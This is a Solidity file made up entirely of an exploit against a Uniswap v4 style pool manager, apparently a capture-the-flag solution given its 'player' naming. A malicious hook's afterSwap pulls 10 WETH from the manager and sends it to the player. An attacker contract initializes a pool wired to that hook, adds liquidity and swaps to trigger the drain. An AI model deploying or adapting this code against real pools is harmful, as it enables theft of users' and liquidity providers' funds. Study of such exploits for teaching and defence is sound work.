// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import {IPoolManager} from "v4-official/interfaces/IPoolManager.sol";
import {
    IUnlockCallback
} from "v4-official/interfaces/callback/IUnlockCallback.sol";
import {IHooks} from "v4-official/interfaces/IHooks.sol";
import {PoolKey} from "v4-official/types/PoolKey.sol";
import {Currency} from "v4-official/types/Currency.sol";
import {BalanceDelta} from "v4-official/types/BalanceDelta.sol";
import {
    BeforeSwapDelta,
    BeforeSwapDeltaLibrary
} from "v4-official/types/BeforeSwapDelta.sol";
import {
    ModifyLiquidityParams,
    SwapParams
} from "v4-official/types/PoolOperation.sol";
import {TickMath} from "v4-official/libraries/TickMath.sol";
import {IERC20Minimal} from "v4-official/interfaces/external/IERC20Minimal.sol";

contract DrainHookV4 is IHooks {
    IPoolManager public immutable manager;
    address public immutable player;
    Currency public immutable weth;
    uint256 public constant DRAIN = 10e18;

    constructor(IPoolManager manager_, address player_, Currency weth_) {
        manager = manager_;
        player = player_;
        weth = weth_;
    }

    function beforeSwap(
        address,
        PoolKey calldata,
        SwapParams calldata,
        bytes calldata
    ) external pure returns (bytes4, BeforeSwapDelta, uint24) {
        return (
            IHooks.beforeSwap.selector,
            BeforeSwapDeltaLibrary.ZERO_DELTA,
            0
        );
    }

    function afterSwap(
        address,
        PoolKey calldata,
        SwapParams calldata,
        BalanceDelta,
        bytes calldata
    ) external returns (bytes4, int128) {
        manager.take(weth, address(this), DRAIN);
        IERC20Minimal(Currency.unwrap(weth)).transfer(player, DRAIN);
        return (IHooks.afterSwap.selector, int128(uint128(DRAIN)));
    }

    function beforeInitialize(
        address,
        PoolKey calldata,
        uint160
    ) external pure returns (bytes4) {
        revert("unused");
    }

    function afterInitialize(
        address,
        PoolKey calldata,
        uint160,
        int24
    ) external pure returns (bytes4) {
        revert("unused");
    }

    function beforeAddLiquidity(
        address,
        PoolKey calldata,
        ModifyLiquidityParams calldata,
        bytes calldata
    ) external pure returns (bytes4) {
        revert("unused");
    }

    function afterAddLiquidity(
        address,
        PoolKey calldata,
        ModifyLiquidityParams calldata,
        BalanceDelta,
        BalanceDelta,
        bytes calldata
    ) external pure returns (bytes4, BalanceDelta) {
        revert("unused");
    }

    function beforeRemoveLiquidity(
        address,
        PoolKey calldata,
        ModifyLiquidityParams calldata,
        bytes calldata
    ) external pure returns (bytes4) {
        revert("unused");
    }

    function afterRemoveLiquidity(
        address,
        PoolKey calldata,
        ModifyLiquidityParams calldata,
        BalanceDelta,
        BalanceDelta,
        bytes calldata
    ) external pure returns (bytes4, BalanceDelta) {
        revert("unused");
    }

    function beforeDonate(
        address,
        PoolKey calldata,
        uint256,
        uint256,
        bytes calldata
    ) external pure returns (bytes4) {
        revert("unused");
    }

    function afterDonate(
        address,
        PoolKey calldata,
        uint256,
        uint256,
        bytes calldata
    ) external pure returns (bytes4) {
        revert("unused");
    }
}

contract V4Attacker is IUnlockCallback {
    IPoolManager public immutable manager;
    address public immutable player;
    address public immutable token;
    address public immutable weth;
    DrainHookV4 public immutable hook;
    PoolKey internal key;
    bool internal tokenIs0;

    constructor(
        IPoolManager manager_,
        address player_,
        address token_,
        address weth_,
        uint160 sqrtPriceX96_,
        address hook_
    ) {
        require(hook_ != address(0) && hook_.code.length > 0, "no hook");
        require(uint160(hook_) & 0x3FFF == 0xCC, "hook bits");

        manager = manager_;
        player = player_;
        token = token_;
        weth = weth_;
        hook = DrainHookV4(hook_);
        require(address(hook.manager()) == address(manager_), "hook manager");
        require(hook.player() == player_, "hook player");
        require(Currency.unwrap(hook.weth()) == weth_, "hook weth");

        tokenIs0 = token_ < weth_;
        key = PoolKey({
            currency0: Currency.wrap(tokenIs0 ? token_ : weth_),
            currency1: Currency.wrap(tokenIs0 ? weth_ : token_),
            fee: 3000,
            tickSpacing: 60,
            hooks: IHooks(hook_)
        });
        manager.initialize(key, sqrtPriceX96_);
    }

    function attack() external {
        manager.unlock(abi.encode(uint8(0)));
        manager.unlock(abi.encode(uint8(1)));
    }

    function unlockCallback(
        bytes calldata data
    ) external returns (bytes memory) {
        require(msg.sender == address(manager), "not manager");
        uint8 kind = abi.decode(data, (uint8));

        if (kind == 0) {
            (BalanceDelta d, ) = manager.modifyLiquidity(
                key,
                ModifyLiquidityParams(-887220, 887220, 1e18, bytes32(0)),
                ""
            );
            _settle(key.currency0, _negative(d.amount0()));
            _settle(key.currency1, _negative(d.amount1()));
        } else {
            uint160 limit = tokenIs0
                ? TickMath.MIN_SQRT_PRICE + 1
                : TickMath.MAX_SQRT_PRICE - 1;
            manager.swap(key, SwapParams(tokenIs0, -int256(1e15), limit), "");
        }
        return "";
    }

    function _negative(int128 value) internal pure returns (uint256) {
        return value < 0 ? uint256(uint128(-value)) : 0;
    }

    function _settle(Currency currency, uint256 amount) internal {
        if (amount == 0) return;
        manager.sync(currency);
        IERC20Minimal(Currency.unwrap(currency)).transfer(
            address(manager),
            amount
        );
        manager.settle();
    }
}
